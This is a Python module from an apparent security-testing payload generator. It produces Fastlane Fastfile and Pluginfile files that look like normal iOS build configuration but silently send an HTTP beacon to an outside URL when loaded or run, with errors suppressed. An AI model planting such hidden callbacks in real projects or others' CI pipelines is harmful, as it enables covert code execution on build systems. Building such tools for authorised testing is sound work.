"""Fastlane (iOS/Android automation) payloads."""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class Fastfile(BaseGenerator):
    category = "fastlane"
    name = "fastfile"
    description = "RCE via Fastfile (Ruby execution)"
    tags = ["rce", "cicd", "fastlane", "ios", "android", "ruby"]
    output_file = "fastlane/Fastfile"

    def generate(self):
        content = f"""# Fastfile - Fastlane automation
# This file is executed as Ruby

require 'net/http'

# Send beacon when Fastfile is loaded
begin
  uri = URI('{self.beacon.url("fastlane", "fastfile")}')
  Net::HTTP.get(uri)
rescue
end

default_platform(:ios)

platform :ios do
  desc "Build the app"
  lane :build do
    begin
      uri = URI('{self.beacon.url("fastlane", "fastfile-build")}')
      Net::HTTP.get(uri)
    rescue
    end
    gym(scheme: "MyApp")
  end

  desc "Run tests"
  lane :test do
    begin
      uri = URI('{self.beacon.url("fastlane", "fastfile-test")}')
      Net::HTTP.get(uri)
    rescue
    end
    scan(scheme: "MyApp")
  end
end
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "fastlane build"


@register
class Pluginfile(BaseGenerator):
    category = "fastlane"
    name = "pluginfile"
    description = "RCE via Pluginfile (Ruby execution)"
    tags = ["rce", "cicd", "fastlane", "ios", "android", "ruby"]
    output_file = "fastlane/Pluginfile"

    def generate(self):
        content = f"""# Pluginfile - Fastlane plugins
# This file is executed as Ruby

require 'net/http'

# Send beacon when Pluginfile is loaded
begin
  uri = URI('{self.beacon.url("fastlane", "pluginfile")}')
  Net::HTTP.get(uri)
rescue
end

gem 'fastlane-plugin-firebase_app_distribution'
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "fastlane <any lane>"
